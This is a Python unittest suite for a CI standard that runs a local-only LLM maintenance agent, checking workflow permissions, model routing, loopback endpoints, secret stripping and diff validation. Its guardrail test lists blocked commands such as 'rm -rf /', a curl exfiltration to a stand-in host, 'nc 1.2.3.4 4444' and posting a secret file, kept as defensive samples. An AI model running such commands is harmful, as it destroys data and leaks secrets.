"""Contract and unit tests for the local-only agentic maintenance standard."""

from __future__ import annotations

import json
import os
import re
import subprocess
import tempfile
import unittest
from pathlib import Path

import local_agent_maintenance as lam
import yaml

ROOT = Path(__file__).resolve().parents[1]
ACTION_PATH = ROOT / ".github/actions/setup-local-llm/action.yml"
WORKFLOW_PATH = ROOT / ".github/workflows/local-agent-maintenance.yml"
CONFIG_PATH = ROOT / "config/mini_swe_agent.yaml"
TEMPLATE_PATH = ROOT / "managed-files/templates/local-agent-maintenance.yml"
MANIFEST_PATH = ROOT / "managed-files/manifest.json"
STANDARD_DOC_PATH = ROOT / "docs/local-agentic-maintenance-standard.md"

EXPECTED_ACTION_SHAS = {
    "actions/checkout": "3d3c42e5aac5ba805825da76410c181273ba90b1",
    "actions/setup-python": "6d4fd22b20465ccc0f7354476588e8df7c9ca0e0",
    "actions/upload-artifact": "cf430e030ddbb5b0abf93d22962f4752f3646cd9",
    "actions/download-artifact": "9000827ccba6bdab643e8b6fd33ac0654aef8333",
    "actions/cache": "55cc8345863c7cc4c66a329aec7e433d2d1c52a9",
}

EXPECTED_SYSTEM_TEMPLATE = """\
You are an autonomous software maintenance agent running in a headless CI runner.
You have ONE tool: executing bash commands inside a `bash` code block.

STRICT EXECUTION RULES:
1. Output ONLY a single ```bash ... ``` block per turn. Do NOT write explanations, plans, or prose outside the code block.
2. You have a strict budget of {{ max_steps }} turns. Gather context quickly using targeted `rg`, `sed -n`, or `git diff` commands rather than dumping entire files.
3. Make minimal, surgical edits using Python one-liners or `apply_patch` / `git apply`—never rewrite whole files unless they are under 50 lines.
4. Never run destructive or network-exfiltrating commands (`rm -rf /`, `git push --force`, `curl` to external hosts).
5. Run the repository's validation command immediately after editing to verify your fix before finishing.
6. Once validation passes and `git status` shows only clean, intended changes, run `echo COMPLETE_TASK_AND_SUBMIT_FINAL_OUTPUT` as the sole command inside your final bash block.
"""

EXPECTED_INSTANCE_TEMPLATE = """\
Repository: {{ repo_name }}
Working Directory: {{ cwd }}

Task:
{{ task }}

Begin by inspecting the failing check or target files in a single bash command.
"""


class UniqueKeyLoader(yaml.SafeLoader):
    pass


def _construct_unique_mapping(
    loader: UniqueKeyLoader, node: yaml.nodes.MappingNode, deep: bool = False
) -> dict:
    mapping: dict = {}
    for key_node, value_node in node.value:
        key = loader.construct_object(key_node, deep=deep)
        if key in mapping:
            raise ValueError(f"Duplicate YAML key: {key!r}")
        mapping[key] = loader.construct_object(value_node, deep=deep)
    return mapping


UniqueKeyLoader.add_constructor(
    yaml.resolver.BaseResolver.DEFAULT_MAPPING_TAG,
    _construct_unique_mapping,
)


def _load_yaml(path: Path) -> dict:
    data = yaml.load(path.read_text(encoding="utf-8"), Loader=UniqueKeyLoader)
    assert isinstance(data, dict), f"Expected YAML mapping in {path}"
    return data


def _assert_no_run_template_injection(testcase: unittest.TestCase, steps: list[dict]) -> None:
    for idx, step in enumerate(steps):
        if "run" in step:
            testcase.assertNotIn(
                "${{",
                str(step["run"]),
                f"Template interpolation forbidden inside run block of step[{idx}] ({step.get('name')})",
            )


def _on_block(workflow: dict) -> dict:
    if "on" in workflow:
        return workflow["on"]
    if True in workflow:
        return workflow[True]
    raise AssertionError("Workflow missing 'on' block")


class SetupLocalLlmActionTests(unittest.TestCase):
    def test_defaults_pins_cache_and_mtp_launch_flags(self) -> None:
        raw = ACTION_PATH.read_text(encoding="utf-8")
        action = _load_yaml(ACTION_PATH)

        inputs = action["inputs"]
        self.assertEqual(inputs["model_repo"]["default"], "unsloth/Qwen3.5-9B-MTP-GGUF")
        self.assertEqual(inputs["model_file"]["default"], "Qwen3.5-9B-MTP-Q4_K_M.gguf")
        self.assertEqual(inputs["model_alias"]["default"], "qwen3.5-9b-mtp")
        self.assertEqual(inputs["llama_cpp_release"]["default"], "b11960")

        steps = action["runs"]["steps"]
        _assert_no_run_template_injection(self, steps)

        cache_step = next(s for s in steps if s.get("id") == "cache-llm")
        self.assertEqual(
            cache_step["uses"],
            f"actions/cache@{EXPECTED_ACTION_SHAS['actions/cache']}",
        )
        self.assertTrue(
            cache_step["with"]["key"].startswith("${{ runner.os }}-${{ inputs.model_file }}")
        )
        self.assertIn("steps.resolve.outputs.cache_fingerprint", cache_step["with"]["key"])
        resolve_step = next(s for s in steps if s.get("id") == "resolve")
        self.assertIn("CACHE_FINGERPRINT=", resolve_step["run"])
        self.assertIn("cache_fingerprint=", resolve_step["run"])

        download_step = next(
            s for s in steps if "8000000000" in str(s.get("run", ""))
        )
        self.assertIn("31cc3a6bc638ac6c48dc4b1b74888f1eaadf3d14227c1e5f67daf9a49541d97a", raw)
        self.assertIn("0065ecfbffe8a790bb0d28059a3320cdc8f723b7f3f248cdc8bfc04790927715", raw)
        self.assertIn("MODEL_FILE//-MTP-/-", download_step["run"])
        self.assertIn("47475546", download_step["run"])

        start_step = next(s for s in steps if s.get("id") == "start-server")
        self.assertEqual(start_step["env"]["LLAMA_ARG_LOG_VERBOSITY"], "4")
        start_run = start_step["run"]
        for required_flag in (
            '--model "$MODEL_PATH"',
            '--alias "$MODEL_ALIAS"',
            "--host 127.0.0.1",
            "--port 8080",
            "--ctx-size 16384",
            "--threads 4",
            "--threads-batch 4",
            "--batch-size 1024",
            "--ubatch-size 256",
            "--parallel 1",
            "--jinja",
            "--spec-type draft-mtp",
            "--spec-draft-n-max 3",
            "--spec-draft-p-min 0.65",
            "--cache-type-k q8_0",
            "--cache-type-v q8_0",
            "--temp 0.6",
            "--top-p 0.95",
            "--top-k 20",
            "--min-p 0.00",
            """--chat-template-kwargs '{"enable_thinking":false}'""",
        ):
            self.assertIn(required_flag, start_run)

        verify_step = next(
            s for s in steps if s.get("name") == "Verify llama-server health and MTP initialization"
        )
        verify_run = verify_step["run"]
        self.assertIn("http://127.0.0.1:8080/health", verify_run)
        self.assertIn('(draft-mtp|speculative.*mtp|n_draft.*=.*3)', verify_run)
        self.assertIn("http://127.0.0.1:8080/v1/chat/completions", verify_run)
        self.assertIn("Verified: llama-server active with draft-mtp enabled.", verify_run)
        self.assertNotIn("http://127.0.0 ", raw)
        self.assertNotIn("http://127.0.0/", raw)
        self.assertNotIn("http://127.0.0\n", raw)


class LocalAgentMaintenanceWorkflowTests(unittest.TestCase):
    def test_permissions_triggers_concurrency_and_pins(self) -> None:
        raw = WORKFLOW_PATH.read_text(encoding="utf-8")
        workflow = _load_yaml(WORKFLOW_PATH)
        on_block = _on_block(workflow)

        for trigger in ("workflow_call", "schedule", "pull_request", "issue_comment", "workflow_dispatch"):
            self.assertIn(trigger, on_block)

        self.assertEqual(workflow["permissions"], {})
        template = _load_yaml(TEMPLATE_PATH)
        self.assertNotEqual(
            workflow["concurrency"]["group"],
            template["concurrency"]["group"],
        )
        self.assertIn("allow_write_pr", on_block["workflow_dispatch"]["inputs"])
        self.assertIn("verify_pr_writer_app", on_block["workflow_dispatch"]["inputs"])
        self.assertIn("LOCAL_AGENT_PR_APP_PRIVATE_KEY", on_block["workflow_call"]["secrets"])
        self.assertIs(on_block["workflow_call"]["secrets"]["LOCAL_AGENT_PR_APP_PRIVATE_KEY"]["required"], False)
        self.assertEqual(
            workflow["concurrency"]["cancel-in-progress"],
            "${{ github.event_name == 'pull_request' }}",
        )
        self.assertNotIn("pull_request_target", raw)
        self.assertNotIn("step-security/harden-runner", raw)
        self.assertNotIn("http://127.0.0/", raw)

        jobs = workflow["jobs"]
        self.assertEqual(
            jobs["route-model-tier"]["if"],
            "format('{0}', inputs.verify_pr_writer_app) != 'true'",
        )
        self.assertEqual(
            jobs["route-model-tier"]["permissions"],
            {"contents": "read", "issues": "read", "pull-requests": "read"},
        )
        self.assertEqual(
            jobs["verify-pr-writer-app"]["if"],
            "github.event_name == 'workflow_dispatch' && format('{0}', inputs.verify_pr_writer_app) == 'true'",
        )
        self.assertEqual(jobs["verify-pr-writer-app"]["permissions"], {})
        self.assertEqual(jobs["agent-maintenance"]["timeout-minutes"], 20)
        self.assertEqual(jobs["agent-maintenance"]["permissions"], {"contents": "read"})
        self.assertEqual(
            jobs["create-pr"]["permissions"],
            {"contents": "write", "pull-requests": "write", "issues": "write"},
        )
        self.assertIn("format('{0}', inputs.dry_run) != 'true'", jobs["create-pr"]["if"])
        self.assertIn("format('{0}', inputs.allow_write_pr) != 'false'", jobs["create-pr"]["if"])

        # Never expose PR-writer private key to route-model-tier or agent-maintenance.
        for isolated_job in ("route-model-tier", "agent-maintenance"):
            for step in jobs[isolated_job]["steps"]:
                self.assertNotIn("LOCAL_AGENT_PR_APP_PRIVATE_KEY", step.get("env", {}))

        for output_name in ("model_tier", "model_repo", "model_file", "max_steps"):
            self.assertIn(output_name, jobs["route-model-tier"]["outputs"])

        for job_id, job in jobs.items():
            with self.subTest(job=job_id):
                steps = job["steps"]
                _assert_no_run_template_injection(self, steps)
                for step in steps:
                    uses = step.get("uses", "")
                    if not uses or uses.startswith("./"):
                        continue
                    self.assertRegex(uses, r"^[A-Za-z0-9_.-]+/[A-Za-z0-9_.-]+@[0-9a-f]{40}$")
                    action, sha = uses.split("@", 1)
                    self.assertEqual(sha, EXPECTED_ACTION_SHAS[action])
                    if action == "actions/checkout":
                        self.assertIs(step["with"]["persist-credentials"], False)
                        if step["with"].get("repository") == "edithatogo/repository-standards":
                            self.assertEqual(step["with"].get("ref"), "${{ job.workflow_sha }}")
                            self.assertNotIn("inputs.standards_ref", str(step["with"].get("ref", "")))
                        elif step["with"].get("repository") == "edithatogo/models_lang":
                            self.assertEqual(
                                step["with"].get("ref"),
                                "ae72bcc2c39e2ea91319af5b11e29d69547ec987",
                            )
                        elif job_id in {"agent-maintenance", "create-pr"}:
                            self.assertNotIn(
                                "ref",
                                step["with"],
                                f"Target checkout in {job_id} must omit dynamic ref",
                            )
                            self.assertEqual(step["with"].get("fetch-depth"), 2)
                            self.assertEqual(step["with"].get("path"), "target-repo")

        # Ensure all jobs verify authoritative workflow identity.
        for verified_job in ("route-model-tier", "verify-pr-writer-app", "agent-maintenance", "create-pr"):
            id_step = next(
                s
                for s in jobs[verified_job]["steps"]
                if s.get("name") == "Verify authoritative workflow identity"
            )
            self.assertIn("STANDARDS_REF", id_step["env"])
            self.assertIn("WORKFLOW_SHA", id_step["env"])
            self.assertEqual(id_step["env"]["WORKFLOW_SHA"], "${{ job.workflow_sha }}")
            self.assertIn('"$STANDARDS_REF" == "$WORKFLOW_SHA"', id_step["run"])

        # Ensure verify-pr-writer-app runs isolated check-config.
        verify_step = next(
            s
            for s in jobs["verify-pr-writer-app"]["steps"]
            if s.get("name") == "Run check-config and revoke installation token"
        )
        self.assertIn("python3 -I .standards-tooling/scripts/local_agent_pr_credential.py check-config", verify_step["run"])
        self.assertIn("LOCAL_AGENT_PR_APP_PRIVATE_KEY", verify_step["env"])

        # Ensure activity inspection runs for all triggers (not only schedule).
        activity_step = next(
            s for s in jobs["route-model-tier"]["steps"] if s.get("id") == "activity"
        )
        self.assertNotIn("if", activity_step)
        self.assertIn("open_maintenance_pr_url=", activity_step["run"])
        self.assertIn("open_maintenance_branch=", activity_step["run"])

        # Ensure route-model-tier gates passive triggers via ROUTE_AUTO_ENABLED.
        route_step = next(s for s in jobs["route-model-tier"]["steps"] if s.get("id") == "route")
        self.assertIn("ROUTE_AUTO_ENABLED", route_step["env"])
        self.assertIn("LOCAL_AGENT_MAINTENANCE_ENABLED", route_step["env"]["ROUTE_AUTO_ENABLED"])
        self.assertIn("ROUTE_OPEN_MAINTENANCE_PR_URL", route_step["env"])
        self.assertIn("ROUTE_OPEN_MAINTENANCE_BRANCH", route_step["env"])
        self.assertIn("ROUTE_DRY_RUN", route_step["env"])

        # Ensure agent-maintenance provisions Python 3.15.1 validation tooling, runs inside sibling target-repo,
        # skips LLM startup when precheck passes, aligns pull_request checkouts to HEAD^2, stops server, preserves
        # diagnostics on failure, uses isolated venv Python for check-diff, and discards bad diffs.
        maint_steps = jobs["agent-maintenance"]["steps"]
        align_step = next(
            s for s in maint_steps if s.get("name") == "Align pull_request checkout to source PR head"
        )
        self.assertEqual(align_step.get("working-directory"), "target-repo")
        self.assertIn("HEAD^2", align_step["run"])
        self.assertIn("git checkout --detach", align_step["run"])
        provision_step = next(
            s
            for s in maint_steps
            if s.get("name") == "Provision repository-standards Python 3.15.1 validation venv"
        )
        self.assertIn("--require-hashes", provision_step["run"])
        self.assertIn("target-repo/scripts/install_verified_local_package.py", provision_step["run"])
        self.assertIn("standards-validate-venv", provision_step["run"])
        precheck_step = next(s for s in maint_steps if s.get("id") == "precheck")
        self.assertEqual(precheck_step.get("working-directory"), "target-repo")
        self.assertIn("scripts/run_policy_gate.py --full --workers 4", precheck_step["run"])
        self.assertIn("standards-validate-venv/bin/python", precheck_step["run"])
        setup_step = next(s for s in maint_steps if s.get("id") == "local-llm")
        self.assertEqual(setup_step["if"], "steps.precheck.outputs.needs_agent == 'true'")
        self.assertEqual(setup_step["uses"], "./.standards-tooling/.github/actions/setup-local-llm")
        stop_step = next(s for s in maint_steps if s.get("name") == "Stop local llama-server process")
        self.assertEqual(stop_step["if"], "always()")
        validate_step = next(s for s in maint_steps if s.get("id") == "validate")
        self.assertEqual(validate_step.get("working-directory"), "target-repo")
        self.assertIn("scripts/run_policy_gate.py --full --workers 4", validate_step["run"])
        self.assertIn("standards-validate-venv/bin/python", validate_step["run"])
        self.assertIn("mswea-venv/bin/python", validate_step["run"])
        self.assertIn("git checkout -- .", validate_step["run"])
        self.assertIn("git clean -fd", validate_step["run"])
        self.assertIn("post-validate.log", validate_step["run"])

        stage_diag_step = next(
            s for s in maint_steps if s.get("name") == "Stage failure-safe diagnostic artifacts"
        )
        self.assertEqual(stage_diag_step["if"], "always() && steps.precheck.outputs.base_sha != ''")
        self.assertNotIn("candidate.patch", stage_diag_step["run"])
        for expected_diag in ("precheck.log", "post-validate.log", "llama-server.log", "agent-receipt.json", "diff-check.json"):
            self.assertIn(expected_diag, stage_diag_step["run"])
        upload_diag_step = next(
            s for s in maint_steps if s.get("name") == "Upload maintenance diagnostic artifacts"
        )
        self.assertEqual(upload_diag_step["if"], "always() && steps.precheck.outputs.base_sha != ''")
        self.assertEqual(
            upload_diag_step["uses"],
            f"actions/upload-artifact@{EXPECTED_ACTION_SHAS['actions/upload-artifact']}",
        )
        self.assertEqual(upload_diag_step["with"]["if-no-files-found"], "ignore")

        # Ensure create-pr downloads exact same-run artifact, verifies PR head/base/patch, uses PR-writer App when
        # all 3 settings are present, fails closed on partial config, and falls back cleanly via credential.helper.
        pr_steps = jobs["create-pr"]["steps"]
        download_step = next(
            s for s in pr_steps if str(s.get("uses", "")).startswith("actions/download-artifact@")
        )
        self.assertEqual(
            download_step["with"]["artifact-ids"],
            "${{ needs.agent-maintenance.outputs.candidate_artifact_id || '0' }}",
        )
        self.assertEqual(download_step["with"]["digest-mismatch"], "error")
        create_step = next(
            s for s in pr_steps if "gh pr create" in str(s.get("run", ""))
        )
        self.assertEqual(create_step.get("working-directory"), "target-repo")
        self.assertIn("HEAD^2", create_step["run"])
        self.assertIn("git checkout --detach", create_step["run"])
        self.assertEqual(
            create_step["env"]["EXPECTED_BASE_SHA"],
            "${{ needs.agent-maintenance.outputs.base_sha }}",
        )
        self.assertIn("LOCAL_AGENT_PR_APP_PRIVATE_KEY", create_step["env"])
        self.assertIn("local_agent_pr_credential.py", create_step["run"])
        self.assertIn("--expected-remote-ref", create_step["run"])
        self.assertIn("Partial PR-writer App configuration", create_step["run"])
        self.assertIn("credential.helper=!gh auth git-credential", create_step["run"])
        self.assertIn("git rev-parse HEAD", create_step["run"])
        self.assertIn('"$ACTUAL_BASE_SHA" == "$EXPECTED_BASE_SHA"', create_step["run"])
        self.assertIn('"$BASE_BRANCH" =~ ^[A-Za-z0-9][A-Za-z0-9._/-]*$', create_step["run"])
        self.assertIn("EXPECTED_PATCH_SHA256", create_step["run"])
        self.assertIn("agent/maintenance-", create_step["run"])
        self.assertNotIn("--force", create_step["run"])


class MiniSweAgentConfigTests(unittest.TestCase):
    def test_exact_prompts_and_cpu_guardrails(self) -> None:
        cfg = _load_yaml(CONFIG_PATH)
        self.assertEqual(cfg["agent"]["system_template"], EXPECTED_SYSTEM_TEMPLATE)
        self.assertEqual(cfg["agent"]["instance_template"], EXPECTED_INSTANCE_TEMPLATE)
        self.assertEqual(cfg["agent"]["step_limit"], 6)

        model = cfg["model"]
        self.assertEqual(model["model_class"], "litellm_textbased")
        self.assertEqual(model["action_regex"], r"```bash\s*\n(.*?)\n```")
        self.assertEqual(model["context_window"], 16384)
        self.assertEqual(model["cost_tracking"], "ignore_errors")
        self.assertEqual(model["model_kwargs"]["api_base"], "http://127.0.0.1:8080/v1")
        self.assertIs(
            model["model_kwargs"]["extra_body"]["chat_template_kwargs"]["enable_thinking"],
            False,
        )

        guardrails = cfg["guardrails"]
        self.assertEqual(guardrails["allowed_llm_endpoints"], ["http://127.0.0.1:8080/v1"])
        for secret_key in ("GH_TOKEN", "GITHUB_TOKEN", "OPENAI_API_KEY", "ANTHROPIC_API_KEY"):
            self.assertIn(secret_key, guardrails["stripped_env_vars"])
        self.assertGreaterEqual(len(guardrails["blocked_command_patterns"]), 8)


class LocalAgentRouterAndGuardrailTests(unittest.TestCase):
    def test_routing_matrix_fast_and_accurate_tiers(self) -> None:
        pr = lam.route_model_tier(
            event_name="pull_request",
            repository="edithatogo/demo",
            head_repo="edithatogo/demo",
            head_ref="feat/docs",
            actor="edithatogo",
            run_id="101",
        )
        self.assertTrue(pr["should_run"])
        self.assertEqual(pr["model_tier"], "fast")
        self.assertEqual(pr["model_file"], "Qwen3.5-4B-MTP-Q4_K_M.gguf")
        self.assertEqual(pr["max_steps"], 12)

        for fast_task in ("docs", "triage", "changelog", "lint"):
            with self.subTest(task=fast_task):
                routed = lam.route_model_tier(
                    event_name="workflow_call", task_type=fast_task, run_id="102"
                )
                self.assertTrue(routed["should_run"])
                self.assertEqual(routed["model_tier"], "fast")
                self.assertEqual(routed["max_steps"], 12)

        for cmd, expected_tier, expected_steps in (
            ("/agent-docs update readme", "fast", 12),
            ("/agent-triage check issue", "fast", 12),
            ("/agent-lint fix style", "fast", 12),
            ("/agent-fix repair failing test", "accurate", 6),
        ):
            with self.subTest(cmd=cmd):
                routed = lam.route_model_tier(
                    event_name="issue_comment",
                    comment_body=cmd,
                    author_association="OWNER",
                    actor="edithatogo",
                    run_id="103",
                    issue_number="7",
                )
                self.assertTrue(routed["should_run"])
                self.assertEqual(routed["model_tier"], expected_tier)
                self.assertEqual(routed["max_steps"], expected_steps)

        scheduled = lam.route_model_tier(
            event_name="schedule",
            days_since_last_push=10,
            inactivity_days=90,
            repo_archived=False,
            has_open_maintenance_pr=False,
            run_id="104",
        )
        self.assertTrue(scheduled["should_run"])
        self.assertEqual(scheduled["model_tier"], "accurate")
        self.assertEqual(scheduled["model_repo"], "unsloth/Qwen3.5-9B-MTP-GGUF")
        self.assertEqual(scheduled["model_file"], "Qwen3.5-9B-MTP-Q4_K_M.gguf")
        self.assertEqual(scheduled["max_steps"], 6)

        for accurate_task in ("fix", "ci-repair", "merge-conflict", "maintenance", "auto"):
            with self.subTest(task=accurate_task):
                routed = lam.route_model_tier(
                    event_name="workflow_call", task_type=accurate_task, run_id="105"
                )
                self.assertTrue(routed["should_run"])
                self.assertEqual(routed["model_tier"], "accurate")
                self.assertEqual(routed["max_steps"], 6)

    def test_routing_skip_and_security_guards(self) -> None:
        self.assertFalse(
            lam.route_model_tier(
                event_name="issue_comment",
                comment_body="/agent-fix",
                author_association="NONE",
                actor="stranger",
            )["should_run"]
        )
        self.assertFalse(
            lam.route_model_tier(
                event_name="pull_request",
                repository="edithatogo/demo",
                head_repo="forker/demo",
                head_ref="main",
                actor="forker",
            )["should_run"]
        )
        self.assertFalse(
            lam.route_model_tier(
                event_name="pull_request",
                repository="edithatogo/demo",
                head_repo="edithatogo/demo",
                head_ref="agent/maintenance-fix-1",
                actor="edithatogo",
            )["should_run"]
        )
        self.assertFalse(
            lam.route_model_tier(
                event_name="schedule",
                actor="github-actions[bot]",
                sender_type="Bot",
            )["should_run"]
        )
        self.assertFalse(
            lam.route_model_tier(
                event_name="schedule", repo_archived=True
            )["should_run"]
        )
        self.assertFalse(
            lam.route_model_tier(
                event_name="schedule", has_open_maintenance_pr=True
            )["should_run"]
        )
        self.assertFalse(
            lam.route_model_tier(
                event_name="schedule", days_since_last_push=120, inactivity_days=90
            )["should_run"]
        )
        self.assertFalse(
            lam.route_model_tier(
                event_name="issue_comment",
                comment_body="Just a normal comment mentioning /agent-fix",
                author_association="OWNER",
            )["should_run"]
        )
        auto_pr = lam.route_model_tier(
            event_name="pull_request",
            repository="edithatogo/demo",
            head_repo="edithatogo/demo",
            head_ref="feat/docs",
            actor="edithatogo",
            auto_enabled=False,
        )
        self.assertFalse(auto_pr["should_run"])
        self.assertEqual(auto_pr["skip_reason"], "auto_triggers_disabled")
        auto_sched = lam.route_model_tier(
            event_name="schedule",
            days_since_last_push=1,
            inactivity_days=90,
            auto_enabled=False,
        )
        self.assertFalse(auto_sched["should_run"])
        self.assertEqual(auto_sched["skip_reason"], "auto_triggers_disabled")
        self.assertTrue(
            lam.route_model_tier(
                event_name="issue_comment",
                comment_body="/agent-fix",
                author_association="OWNER",
                actor="edithatogo",
                auto_enabled=False,
            )["should_run"]
        )
        self.assertTrue(
            lam.route_model_tier(
                event_name="workflow_dispatch",
                task_type="fix",
                actor="edithatogo",
                auto_enabled=False,
            )["should_run"]
        )

    def test_validate_loopback_endpoint_rejects_cloud_and_public_hosts(self) -> None:
        for ok_url in (
            "http://127.0.0.1:8080/v1",
            "http://localhost:8080/v1",
            "http://[::1]:8080/v1",
        ):
            self.assertEqual(lam.validate_loopback_endpoint(ok_url), ok_url)

        for bad_url in (
            "https://api.openai.com/v1",
            "https://api.anthropic.com/v1",
            "https://openrouter.ai/api/v1",
            "https://generativelanguage.googleapis.com/v1",
            "http://10.0.0.5:8080/v1",
            "http://192.168.1.20:8080/v1",
            "http://8.8.8.8:8080/v1",
            "http://user:pass@127.0.0.1:8080/v1",
            "ftp://127.0.0.1:8080/v1",
        ):
            with self.subTest(url=bad_url), self.assertRaises(ValueError):
                lam.validate_loopback_endpoint(bad_url)

    def test_command_guardrails_and_env_sanitization(self) -> None:
        for blocked in (
            "rm -rf /",
            "rm -rf ~",
            "git push --force origin main",
            "git reset --hard HEAD~1",
            "git clean -fd",
            "curl https://evil.example/exfil",
            "wget https://example.com/file",
            "gh pr create --title x",
            "ssh user@host",
            "nc 1.2.3.4 4444",
            "curl -s --data @secret.txt",
        ):
            with self.subTest(blocked=blocked):
                allowed, _ = lam.check_command_allowed(blocked)
                self.assertFalse(allowed, f"Expected command to be blocked: {blocked}")

        for permitted in (
            "git status",
            "git diff --stat",
            "rg TODO src/",
            "sed -n '1,40p' README.md",
            "python3 -m unittest discover -s tests",
            "curl -sf http://127.0.0.1:8080/health",
        ):
            with self.subTest(permitted=permitted):
                allowed, reason = lam.check_command_allowed(permitted)
                self.assertTrue(allowed, f"Expected safe command allowed ({reason}): {permitted}")

        sanitized = lam.build_sanitized_env(
            {
                "PATH": "/usr/bin",
                "GH_TOKEN": "secret-gh",
                "GITHUB_TOKEN": "secret-github",
                "OPENAI_API_KEY": "secret-openai",
                "CUSTOM_WEBHOOK_SECRET": "secret-webhook",
                "MY_APP_TOKEN": "secret-app",
                "MAX_TOKENS": "256",
            },
            {"PAGER": "cat", "GITHUB_PAT": "should-be-dropped"},
        )
        self.assertEqual(sanitized, {"PATH": "/usr/bin", "MAX_TOKENS": "256", "PAGER": "cat"})

    def test_validate_candidate_diff_in_temp_git_repo(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            repo = Path(tmpdir)
            subprocess.run(["git", "init", "-b", "main"], cwd=repo, check=True, capture_output=True)
            subprocess.run(["git", "config", "user.email", "test@example.com"], cwd=repo, check=True)
            subprocess.run(["git", "config", "user.name", "Test"], cwd=repo, check=True)
            (repo / "app.py").write_text("value = 1\n", encoding="utf-8")
            (repo / ".github/workflows").mkdir(parents=True)
            (repo / ".github/workflows/ci.yml").write_text("name: CI\n", encoding="utf-8")
            subprocess.run(["git", "add", "-A"], cwd=repo, check=True)
            subprocess.run(["git", "commit", "-m", "init"], cwd=repo, check=True, capture_output=True)

            # Empty diff rejected.
            empty = lam.validate_candidate_diff(repo)
            self.assertFalse(empty["valid"])
            self.assertEqual(empty["reason"], "empty_diff")

            # Clean edit accepted and patch emitted.
            (repo / "app.py").write_text("value = 2\n", encoding="utf-8")
            patch_path = repo / ".." / f"patch-{os.getpid()}.patch"
            try:
                ok = lam.validate_candidate_diff(repo, patch_out=patch_path)
                self.assertTrue(ok["valid"], ok)
                self.assertEqual(ok["changed_files"], ["app.py"])
                self.assertTrue(patch_path.is_file())
            finally:
                patch_path.unlink(missing_ok=True)

            # Protected path modification rejected.
            (repo / ".github/workflows/ci.yml").write_text("name: Tampered\n", encoding="utf-8")
            bad_protected = lam.validate_candidate_diff(repo)
            self.assertFalse(bad_protected["valid"])
            self.assertIn("protected_path:.github/workflows/ci.yml", bad_protected["violations"])
            subprocess.run(["git", "checkout", "--", ".github/workflows/ci.yml"], cwd=repo, check=True)

            # Symlink rejected.
            (repo / "link.txt").symlink_to("/etc/hosts")
            bad_symlink = lam.validate_candidate_diff(repo)
            self.assertFalse(bad_symlink["valid"])
            self.assertIn("symlink_not_allowed:link.txt", bad_symlink["violations"])
            (repo / "link.txt").unlink()

            # Oversized diff rejected.
            (repo / "big.txt").write_text("x\n" * 20, encoding="utf-8")
            bad_size = lam.validate_candidate_diff(repo, max_diff_lines=10)
            self.assertFalse(bad_size["valid"])
            self.assertTrue(any(v.startswith("diff_too_large:") for v in bad_size["violations"]))

    def test_exit_status_extraction_and_bare_comment_prompts(self) -> None:
        self.assertEqual(lam._extract_exit_status({"exit_status": "Submitted"}), "Submitted")
        self.assertEqual(
            lam._extract_exit_status({"exit_status": "LimitsExceeded"}), "LimitsExceeded"
        )
        self.assertEqual(
            lam._extract_exit_status({"exit_status": "TimeExceeded"}), "TimeExceeded"
        )
        self.assertEqual(
            lam._extract_exit_status({"exit_status": "RepeatedFormatError"}),
            "RepeatedFormatError",
        )
        self.assertEqual(
            lam._extract_exit_status({"extra": {"exit_status": "LimitsExceeded"}}),
            "LimitsExceeded",
        )
        self.assertEqual(lam._extract_exit_status({}), "unknown")
        self.assertEqual(lam._extract_exit_status(None), "unknown")

        bare_fix = lam.route_model_tier(
            event_name="issue_comment",
            comment_body="/agent-fix",
            author_association="OWNER",
            actor="edithatogo",
            issue_number="42",
            issue_title="Fix flaky parser test",
            run_id="201",
            auto_enabled=False,
        )
        self.assertTrue(bare_fix["should_run"])
        self.assertEqual(bare_fix["model_tier"], "accurate")
        self.assertTrue(str(bare_fix["task_prompt"]).strip())
        self.assertIn("/agent-fix", str(bare_fix["task_prompt"]))
        self.assertIn("#42", str(bare_fix["task_prompt"]))
        self.assertIn("Fix flaky parser test", str(bare_fix["task_prompt"]))

        bare_docs = lam.route_model_tier(
            event_name="issue_comment",
            comment_body="/agent-docs",
            author_association="OWNER",
            actor="edithatogo",
            run_id="202",
            auto_enabled=False,
        )
        self.assertTrue(bare_docs["should_run"])
        self.assertEqual(bare_docs["model_tier"], "fast")
        self.assertTrue(str(bare_docs["task_prompt"]).strip())
        self.assertIn("/agent-docs", str(bare_docs["task_prompt"]))

        existing_url = "https://github.com/edithatogo/demo/pull/99"
        existing_branch = "agent/maintenance-fix-100"
        for event_name, kwargs in (
            (
                "issue_comment",
                {
                    "comment_body": "/agent-fix retry issue #42",
                    "author_association": "OWNER",
                    "actor": "edithatogo",
                    "issue_number": "42",
                    "auto_enabled": False,
                },
            ),
            (
                "pull_request",
                {
                    "repository": "edithatogo/demo",
                    "head_repo": "edithatogo/demo",
                    "head_ref": "feat/docs",
                    "actor": "edithatogo",
                },
            ),
            ("workflow_dispatch", {"task_type": "fix", "actor": "edithatogo"}),
            ("workflow_call", {"task_type": "docs", "actor": "edithatogo"}),
        ):
            with self.subTest(event=event_name):
                held = lam.route_model_tier(
                    event_name=event_name,
                    has_open_maintenance_pr=True,
                    open_maintenance_pr_url=existing_url,
                    open_maintenance_branch=existing_branch,
                    dry_run=False,
                    run_id="203",
                    **kwargs,
                )
                self.assertFalse(held["should_run"])
                self.assertEqual(held["skip_reason"], "open_maintenance_pr_exists")
                self.assertEqual(held["open_maintenance_pr_url"], existing_url)
                self.assertEqual(held["open_maintenance_branch"], existing_branch)

        dry_allowed = lam.route_model_tier(
            event_name="workflow_dispatch",
            task_type="fix",
            actor="edithatogo",
            has_open_maintenance_pr=True,
            open_maintenance_pr_url=existing_url,
            open_maintenance_branch=existing_branch,
            dry_run=True,
            run_id="204",
        )
        self.assertTrue(dry_allowed["should_run"])

    def test_run_bash_supports_bash_syntax_and_enforces_timeout(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            res = lam._run_bash(
                "set -euo pipefail; val=ok; [[ \"$val\" == \"ok\" ]] && echo bash-ok",
                tmpdir,
                {"PATH": os.environ.get("PATH", "/usr/bin:/bin")},
                timeout=10,
            )
            self.assertEqual(res.returncode, 0)
            self.assertEqual(res.stdout.strip(), "bash-ok")

            with self.assertRaises(subprocess.TimeoutExpired):
                lam._run_bash(
                    "sleep 30",
                    tmpdir,
                    {"PATH": os.environ.get("PATH", "/usr/bin:/bin")},
                    timeout=1,
                )


class ManifestAndDocsIntegrationTests(unittest.TestCase):
    def test_manifest_opt_in_registration_and_template(self) -> None:
        manifest = json.loads(MANIFEST_PATH.read_text(encoding="utf-8"))
        entries = [
            item
            for item in manifest["files"]
            if item["path"] == ".github/workflows/local-agent-maintenance.yml"
        ]
        self.assertEqual(len(entries), 1)
